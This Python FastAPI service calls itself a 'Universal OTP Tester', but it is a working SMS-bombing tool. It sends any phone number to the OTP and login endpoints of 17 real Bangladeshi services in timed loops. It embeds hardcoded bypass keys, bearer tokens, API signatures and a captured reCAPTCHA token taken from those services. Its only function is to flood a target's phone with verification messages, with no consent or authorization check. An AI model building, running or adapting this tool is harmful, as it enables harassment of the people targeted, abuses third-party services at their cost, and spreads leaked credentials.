import asyncio
import uuid
import httpx
from datetime import datetime, timezone
from fastapi import FastAPI, BackgroundTasks
from fastapi.middleware.cors import CORSMiddleware
from pydantic import BaseModel
from typing import Optional

app = FastAPI(title="Universal OTP Tester", version="3.0.0")

# ── CORS — allow all origins so no CORS errors from anywhere ──────────────────
app.add_middleware(
    CORSMiddleware,
    allow_origins=["*"],
    allow_methods=["*"],
    allow_headers=["*"],
)

# ── In-memory stores ──────────────────────────────────────────────────────────
sessions: dict = {}
active_phones: dict = {}  # phone → session_id

# ── Phone sent as-is — just strip spaces ─────────────────────────────────────
def clean(phone: str) -> str:
    return phone.strip().replace(" ", "")

# ── All 17 templates ──────────────────────────────────────────────────────────
async def tpl_sheba(phone: str, client: httpx.AsyncClient) -> dict:
    app_id = "8329815A6D1AE6DD"
    r1 = await client.get(
        f"https://api-accounts.sheba.xyz/api/v1/accountkit/generate/token?app_id={app_id}"
    )
    d1 = r1.json()
    if d1.get("code") != 200 or not d1.get("token"):
        raise Exception(f"Token failed: {d1.get('message')}")
    r2 = await client.post(
        "https://accountkit.sheba.xyz/api/shoot-otp",
        headers={
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json;charset=utf-8",
            "custom-headers": '{"portal-name":"Customer Web"}',
        },
        json={"mobile": phone, "app_id": app_id, "api_token": d1["token"]},
    )
    d2 = r2.json()
    if d2.get("message") != "Good.":
        raise Exception(d2.get("message", "Failed"))
    return {"message": d2["message"], "retry_after": d2.get("can_retry_after")}


async def tpl_arogga(phone: str, client: httpx.AsyncClient) -> dict:
    r = await client.post(
        "https://api.arogga.com/auth/v1/sms/send?f=mweb&b=Chrome&v=139.0.0.0&os=Android&osv=10",
        headers={"Content-Type": "application/x-www-form-urlencoded"},
        content=f"mobile={phone}&fcmToken=&referral=",
    )
    d = r.json()
    if d.get("status") != "success":
        raise Exception(d.get("message", "Failed"))
    return {"message": d["message"], "otp_digits": d.get("data", {}).get("otpDigitCount")}


async def tpl_gp(phone: str, client: httpx.AsyncClient) -> dict:
    r = await client.post(
        "https://gpfi-api.grameenphone.com/api/v1/fwa/request-for-otp",
        headers={"Accept": "application/json, text/plain, */*", "Content-Type": "application/json"},
        json={"phone": phone, "email": "", "language": "en"},
    )
    d = r.json()
    if not d.get("status"):
        raise Exception(d.get("data", {}).get("msg", "Failed"))
    return {"message": d["data"]["msg"], "validity_sec": d["data"].get("otpValidityTime")}


async def tpl_banglalink(phone: str, client: httpx.AsyncClient) -> dict:
    r = await client.post(
        "https://banglalinkwifi.banglalink.net/nexus/api/v1/auth/send-otp",
        headers={"accept": "application/json", "accept-language": "en", "content-type": "application/json"},
        json={"msisdn": phone},
    )
    d = r.json()
    if d.get("status") != "success":
        raise Exception(d.get("message", "Failed"))
    return {"message": d["message"]}


async def tpl_apex(phone: str, client: httpx.AsyncClient) -> dict:
    r = await client.post(
        "https://api.apex4u.com/api/auth/login",
        headers={"Accept": "application/json, text/plain, */*", "Content-Type": "application/json"},
        json={"phoneNumber": phone},
    )
    d = r.json()
    if not d.get("OtpExist"):
        raise Exception("OTP not triggered")
    return {"otp_exist": d["OtpExist"], "user_exists": d.get("UserExist"), "expiry": d.get("ExpiryTime")}


async def tpl_osudpotro(phone: str, client: httpx.AsyncClient) -> dict:
    r = await client.post(
        "https://api.osudpotro.com/api/v1/users/send_otp",
        headers={"Accept": "application/json, text/plain, */*", "Content-Type": "application/json;charset=utf-8"},
        json={"mobile": phone, "deviceToken": "web", "language": "en", "os": "web"},
    )
    d = r.json()
    if not d.get("status"):
        raise Exception(d.get("message", "Failed"))
    return {"message": d["message"]}


async def tpl_bioscope(phone: str, client: httpx.AsyncClient) -> dict:
    r = await client.post(
        "https://api-dynamic.bioscopelive.com/v2/auth/login?country=BD&platform=web&language=en",
        headers={"Accept": "application/json", "Content-Type": "application/json", "Authorization": ""},
        json={"number": phone},
    )
    d = r.json()
    if not d.get("success"):
        raise Exception(d.get("message", "Failed"))
    return {"message": d["message"]}


async def tpl_ghoori(phone: str, client: httpx.AsyncClient) -> dict:
    r = await client.post(
        "https://api.ghoorilearning.com/api/auth/signup/otp?_app_platform=web",
        headers={"Accept": "application/json, text/plain, */*", "Content-Type": "application/json"},
        json={"mobile_no": phone},
    )
    d = r.json()
    if not d.get("message"):
        raise Exception("No response message")
    return {"message": d["message"]}


async def tpl_applink(phone: str, client: httpx.AsyncClient) -> dict:
    r = await client.post(
        "https://applink.com.bd/appstore-v4-server/login/otp/request",
        headers={"content-type": "application/json"},
        json={"msisdn": phone},
    )
    d = r.json()
    if d.get("statusCode") != "S1000":
        raise Exception(d.get("statusMessage", "Failed"))
    return {"message": d["statusMessage"], "request_id": d.get("payload", {}).get("requestId")}


async def tpl_singer(phone: str, client: httpx.AsyncClient) -> dict:
    r = await client.post(
        "https://www.singerbd.com/api/auth/otp/login",
        headers={
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json",
            "x-api-key": "1234",
            "x-from-service": "web",
        },
        json={"login": phone},
    )
    d = r.json()
    if not d.get("message"):
        raise Exception("No message in response")
    return {"message": d["message"], "resend_after": d.get("details", {}).get("resendAfter")}


async def tpl_shwapno(phone: str, client: httpx.AsyncClient) -> dict:
    r = await client.post(
        "https://www.shwapno.com/api/auth",
        headers={"content-type": "application/json"},
        json={"phoneNumber": phone},
    )
    d = r.json()
    if not d.get("phoneNumber"):
        raise Exception(d.get("message", "Failed"))
    return {"phone": d["phoneNumber"], "max_attempts": d.get("maxAttemptsPerHour"), "buffer_time": d.get("otpBufferTime")}


async def tpl_trucklagbe(phone: str, client: httpx.AsyncClient) -> dict:
    headers = {
        "X-Bypass-Auth-Key": "b6253a42-50bf-444a-8017-cd1319f4e79b-b280108f-3bdc-4ea7-964e-07e841cb5c90",
        "Accept": "application/json, text/plain, */*",
        "Content-Type": "application/json",
    }
    await client.post(
        "https://tethys.trucklagbe.com/tl_gateway/tl_login/130/checkUserStatus",
        headers=headers,
        json={"phone": phone},
    )
    r2 = await client.post(
        "https://tethys.trucklagbe.com/tl_gateway/tl_login/130/loginWithPhoneNo",
        headers={
            **headers,
            "lat": "0", "lng": "0", "source": "website",
            "ut": "7TCEAKQLeGXk87hW664ok7rbv8t2qq4rl2dexBFDkhzW2GTG7fQ7s1FZ2AD3AhkzTpbA2BP66/1Ep+TxALjFlYJYMspCRscV5c/rd/cfVtpvTdveJJPT9Ln2m0tQm4Tuu7iauG1jHRW/fV4LIIo8PCyuFAtBl2wscKP5JUuJ+U475mAgqqCn/NDlZ0ureK2z",
            "deviceId": "103.197.249.1411778587525960",
        },
        json={"userType": "shipper", "phoneNo": phone},
    )
    d2 = r2.json()
    if r2.status_code != 200:
        raise Exception("Login step failed")
    u = d2[0] if isinstance(d2, list) else d2
    return {"userId": u.get("userId"), "firstTimeUser": u.get("firstTimeUser")}


async def tpl_sindabad(phone: str, client: httpx.AsyncClient) -> dict:
    await client.post(
        "https://m2ce.sindabad.com/rest/V1/EasyLogin/isMobileAvailable",
        headers={
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json",
            "Authorization": "App ab5c3a278cc88558dc6b347f7a3a4ca0-3e9ad38b-d469-4ee1-bf94-d9b2886d9073",
        },
        json={"customerMobile": phone, "websiteId": 1},
    )
    r2 = await client.post(
        "https://offers.sindabad.com/api/mobile-otp",
        headers={
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json",
            "Authorization": "Bearer NDdweWQ2OTJwbDNiYjR6azMyazJpenBrdHQ2MjYybnZhc2luZGFiYWRjb21tb3ppbGxhNTAgbGludXggYW5kcm9pZCAxMCBrIGFwcGxld2Via2l0NTM3MzYga2h0bWwgbGlrZSBnZWNrbyBjaHJvbWUxMzkwMDAwIG1vYmlsZSBzYWZhcmk1MzczNmJhbmRvcjNkZTUyNTBlZGRhODdmYjcwMGQxYjhmN2RmNmI5NmUw",
        },
        json={"key": "3de5250edda87fb700d1b8f7df6b96e0", "mobile": phone},
    )
    d2 = r2.json()
    if str(d2.get("error")) not in ("false", "False"):
        raise Exception(d2.get("message", "Failed"))
    return {"message": d2.get("message"), "msg_id": d2.get("msg_id")}


async def tpl_ekhanei(phone: str, client: httpx.AsyncClient) -> dict:
    r = await client.post(
        "https://api.ekhanei.com/api/v1/phone-signup-request",
        headers={"Accept": "application/json", "Content-Type": "application/json"},
        json={"phone": phone},
    )
    d = r.json()
    if not d.get("success"):
        raise Exception(d.get("message", "Failed"))
    return {"message": d["message"]}


async def tpl_shajgoj(phone: str, client: httpx.AsyncClient) -> dict:
    r = await client.post(
        "https://bk.shajgoj.com/api/customers/send-otp",
        headers={"Accept": "application/json, text/plain, */*", "Content-Type": "application/json"},
        json={
            "recaptcha": "0cAFcWeA7YYPtwm3aNkTadCfN12-OG5sjtXN4KYpXoTrDAsFsPFR-jgShdH0BuetmIUeLUjz2DTyaT0Yh9Ea9a4hI_TAx6q_nWzTSdOAvRYbWOiRnltWw60xCpQNqOQFW_fqZjY6EfSrcb9gRkaLFtNVaHb-3ip9PVwz9oAOHgfl9LsIkgt1cTNkSXbMXcCnGrVmsC1XbsYCE0mJ43Xeo-Xf8iYONlx5jRrNogIxb1NniGT6N8V3noUYw1uOBl-NVA4N380Px7ls5R5TU8AzKl54YNPppfQyFQ7A255_PHgxtm1gVnVcET2aeYexNes4Fc88fYiIvXnESRTygjLpKri7tpot5J639mOREIzhPdh0kYTV0fuY295hSp5I61r9elVGEf5Dnv1OgZQUerJsZR8SrY60ZZXtDBpRslt4qv8xK11wRuhToXMXIRSIg1dFo6Mnyev9lOzd43p4u_o_5QqCyVbiVT_2NZrAHuo2lYclpqyAHNuMe4hoK97M_X_Tvg-Z-qw3ARo-dyVCvA_FGM3am7uIkG3sAvFCnlZrXCAZ1jmZzB9DPVe2fiDVBekolcsFrA-mvtKijjq9Fg7aH6mdUOxEfnU6WFhSAXSzxvp6lqW-UaxcvtKgDewwx-VuHQdWbRQdXOBxEy5nkEFj_clvlHuZRjbcr5HqQ4ai7i-Q0wcQQRG2RLuOQVLKJ90jX3dVSJCvT9r2lMdsKZJYoI1IRatImQ8xXrWhu6MoWiphONEcRvdp3J9UU6SQy71K8wleVve1vsRCZM9_ZEULsIYIq6ZcLIx0WuVlV4063oiYacUUBxEbyG41921rJAhL_tHKp_X2EFB48NtE3UFC15EpedctcJu69yC3fZkq62lct0DdgMOSHiAHgOC0ziob6Q8ERROP2Ut0OAYb0sXu_lMBLcwfeiDUNIAiNVleJBWdmx611cbI5YrS3f5XnrNgjbz1sYECgwzgsjFp6ecRq2yPnU5U96Mk4SfT0RXU_Ht_S5ZTOPudJw5EXgJM2Q_Oxs2MQs9rtO-QOQFl04e7P6oSaH4IQKO4LEIJEbnFqh_fdOWJdTMnlXMGHGLUehi01UOZSP7nXRvfJT",
            "phone": phone,
        },
    )
    d = r.json()
    if d.get("status") != 200:
        raise Exception(d.get("message", "Failed"))
    return {"message": d.get("message"), "timer": d.get("timer")}


async def tpl_swap(phone: str, client: httpx.AsyncClient) -> dict:
    r = await client.post(
        "https://api.swap.com.bd/api/v1/send-otp/v2",
        headers={
            "Accept": "application/json, text/plain, */*",
            "Content-Type": "application/json",
            "signature": "iTRYZ7rQ5hRZMQeuQZmUo6pG1n/dlWPyOcirbzFuD3U=",
        },
        json={"phone": phone},
    )
    d = r.json()
    if not d.get("success"):
        raise Exception(d.get("message", "Failed"))
    return {"message": d["message"]}


async def tpl_amarbay(phone: str, client: httpx.AsyncClient) -> dict:
    r = await client.post(
        "https://backend.amarbay.com/user/find_user_by_phone/",
        headers={"Accept": "application/json, text/plain, */*", "Content-Type": "application/json"},
        json={"phone_number": phone},
    )
    d = r.json()
    if not d.get("id"):
        raise Exception(d.get("detail", "Failed"))
    return {"id": d["id"], "phone": d.get("phone_number"), "otp_expiry": d.get("otp_expiry")}


# ── Template registry — phone sent exactly as received ───────────────────────
TEMPLATES = [
    {"id": "sheba",       "name": "Sheba BD",           "fn": tpl_sheba},
    {"id": "arogga",      "name": "Arogga",              "fn": tpl_arogga},
    {"id": "gp",          "name": "Grameenphone GPFI",   "fn": tpl_gp},
    {"id": "banglalink",  "name": "Banglalink WiFi",     "fn": tpl_banglalink},
    {"id": "apex",        "name": "Apex4u",              "fn": tpl_apex},
    {"id": "osudpotro",   "name": "Osudpotro",           "fn": tpl_osudpotro},
    {"id": "bioscope",    "name": "Bioscope",            "fn": tpl_bioscope},
    {"id": "ghoori",      "name": "Ghoori Learning",     "fn": tpl_ghoori},
    {"id": "applink",     "name": "Applink BD",          "fn": tpl_applink},
    {"id": "singer",      "name": "Singer BD",           "fn": tpl_singer},
    {"id": "shwapno",     "name": "Shwapno",             "fn": tpl_shwapno},
    {"id": "trucklagbe",  "name": "Trucklagbe",          "fn": tpl_trucklagbe},
    {"id": "sindabad",    "name": "Sindabad",            "fn": tpl_sindabad},
    {"id": "ekhanei",     "name": "Ekhanei",             "fn": tpl_ekhanei},
    {"id": "shajgoj",     "name": "Shajgoj",             "fn": tpl_shajgoj},
    {"id": "swap",        "name": "Swap BD",             "fn": tpl_swap},
    {"id": "amarbay",     "name": "Amarbay",             "fn": tpl_amarbay},
]

FIRE_DELAY    = 5   # seconds between each template
LOOP_DELAY    = 30  # seconds before looping (first loop)
LOOP_DELAY_2  = 40  # seconds before second+ loops
END_WAIT      = 40  # seconds after all loops done before closing session


# ── Background session runner ─────────────────────────────────────────────────
async def run_session(session_id: str, phone: str):
    session = sessions[session_id]

    try:
        async with httpx.AsyncClient(timeout=20.0, follow_redirects=True) as client:
            loop_num = 0

            while True:
                loop_num += 1
                session["loop_count"] = loop_num
                session["status"] = "running"
                session["results"] = []
                session["completed"] = 0

                # fire all templates
                for i, tpl in enumerate(TEMPLATES):
                    if session.get("cancelled"):
                        session["status"] = "cancelled"
                        return

                    result = {
                        "id": tpl["id"],
                        "name": tpl["name"],
                        "status": "running",
                        "data": None,
                        "error": None,
                        "fired_at": datetime.now(timezone.utc).isoformat(),
                        "finished_at": None,
                    }
                    session["results"].append(result)
                    session["current"] = tpl["name"]

                    try:
                        result["data"] = await tpl["fn"](phone, client)
                        result["status"] = "success"
                    except Exception as e:
                        result["status"] = "failed"
                        result["error"] = str(e)

                    result["finished_at"] = datetime.now(timezone.utc).isoformat()
                    session["completed"] += 1

                    # 5s cooldown between templates
                    if i < len(TEMPLATES) - 1:
                        wait = FIRE_DELAY
                        session["next_at"] = datetime.fromtimestamp(
                            asyncio.get_event_loop().time() + wait + (asyncio.get_event_loop().time() - asyncio.get_event_loop().time()),
                            tz=timezone.utc
                        ).isoformat()
                        await asyncio.sleep(FIRE_DELAY)
                        session["next_at"] = None

                session["current"] = None

                # decide loop delay
                if loop_num == 1:
                    wait_secs = LOOP_DELAY   # 30s after first loop
                else:
                    wait_secs = LOOP_DELAY_2  # 40s after subsequent loops

                session["status"] = "waiting_loop"
                resume_at = datetime.now(timezone.utc).timestamp() + wait_secs
                session["next_loop_at"] = datetime.fromtimestamp(resume_at, tz=timezone.utc).isoformat()

                await asyncio.sleep(wait_secs)
                session["next_loop_at"] = None

                # after loop 2+: wait END_WAIT then close
                if loop_num >= 2:
                    session["status"] = "final_wait"
                    session["closing_at"] = datetime.fromtimestamp(
                        datetime.now(timezone.utc).timestamp() + END_WAIT, tz=timezone.utc
                    ).isoformat()
                    await asyncio.sleep(END_WAIT)
                    break

    except asyncio.CancelledError:
        session["status"] = "cancelled"
    except Exception as e:
        session["status"] = "error"
        session["error"] = str(e)
    finally:
        session["status"] = session.get("status", "done")
        if session["status"] not in ("cancelled", "error"):
            session["status"] = "done"
        session["finished_at"] = datetime.now(timezone.utc).isoformat()
        # remove from active phones
        active_phones.pop(phone, None)


# ── Request model ─────────────────────────────────────────────────────────────
class OTPRequest(BaseModel):
    phone: str


# ── Routes ────────────────────────────────────────────────────────────────────
@app.get("/")
def root():
    return {
        "service": "Universal OTP Tester",
        "version": "3.0.0",
        "total_templates": len(TEMPLATES),
        "templates": [{"id": t["id"], "name": t["name"]} for t in TEMPLATES],
        "defaults": {
            "fire_delay_sec": FIRE_DELAY,
            "loop_1_wait_sec": LOOP_DELAY,
            "loop_2plus_wait_sec": LOOP_DELAY_2,
            "end_wait_sec": END_WAIT,
            "total_loops": 2,
        },
        "endpoint": "POST /send-otp  body: { phone: '01XXXXXXXXX' }",
    }


@app.post("/send-otp")
async def send_otp(req: OTPRequest, background_tasks: BackgroundTasks):
    phone = clean(req.phone)

    if not phone:
        return {"error": "phone is required"}, 400

    # check if already being processed
    if phone in active_phones:
        existing_sid = active_phones[phone]
        existing = sessions.get(existing_sid, {})
        closing_at = existing.get("closing_at") or existing.get("next_loop_at") or existing.get("finished_at")
        return {
            "error": "already_processing",
            "message": f"{phone} is already being processed in an active session.",
            "session_id": existing_sid,
            "current_status": existing.get("status"),
            "current_template": existing.get("current"),
            "loop_count": existing.get("loop_count"),
            "estimated_finish": closing_at,
            "status_url": f"/status/{existing_sid}",
        }

    session_id = str(uuid.uuid4())
    sessions[session_id] = {
        "session_id": session_id,
        "phone": phone,
        "status": "running",
        "current": None,
        "next_at": None,
        "next_loop_at": None,
        "closing_at": None,
        "loop_count": 1,
        "completed": 0,
        "total": len(TEMPLATES),
        "results": [],
        "cancelled": False,
        "started_at": datetime.now(timezone.utc).isoformat(),
        "finished_at": None,
    }
    active_phones[phone] = session_id

    background_tasks.add_task(run_session, session_id, phone)

    return {
        "success": True,
        "session_id": session_id,
        "phone": phone,
        "message": f"Session started — {len(TEMPLATES)} templates, fires every {FIRE_DELAY}s, loops after {LOOP_DELAY}s then {LOOP_DELAY_2}s, closes after {END_WAIT}s",
        "total_templates": len(TEMPLATES),
        "status_url": f"/status/{session_id}",
        "cancel_url": f"/cancel/{session_id}",
    }


@app.get("/status/{session_id}")
def get_status(session_id: str):
    s = sessions.get(session_id)
    if not s:
        return {"error": "Session not found"}
    return s


@app.post("/cancel/{session_id}")
def cancel_session(session_id: str):
    s = sessions.get(session_id)
    if not s:
        return {"error": "Session not found"}
    if s["status"] in ("done", "cancelled"):
        return {"message": f"Session already {s['status']}"}
    s["cancelled"] = True
    active_phones.pop(s["phone"], None)
    return {"success": True, "message": "Session will cancel after current template"}


@app.get("/sessions")
def list_sessions():
    return {
        "total": len(sessions),
        "active": len(active_phones),
        "sessions": [
            {
                "session_id": s["session_id"],
                "phone": s["phone"],
                "status": s["status"],
                "current": s["current"],
                "progress": f"{s['completed']}/{s['total']}",
                "loop_count": s["loop_count"],
                "started_at": s["started_at"],
                "finished_at": s["finished_at"],
            }
            for s in sessions.values()
        ],
    }


# ── Entry point ───────────────────────────────────────────────────────────────
if __name__ == "__main__":
    import uvicorn
    import os
    port = int(os.environ.get("PORT", 3000))
    print(f"\n🔥 OTP Tester starting on port {port}")
    print(f"📋 {len(TEMPLATES)} templates loaded")
    print(f"➡  POST /send-otp  {{phone: '01XXXXXXXXX'}}\n")
    uvicorn.run("otptester:app", host="0.0.0.0", port=port, reload=False)
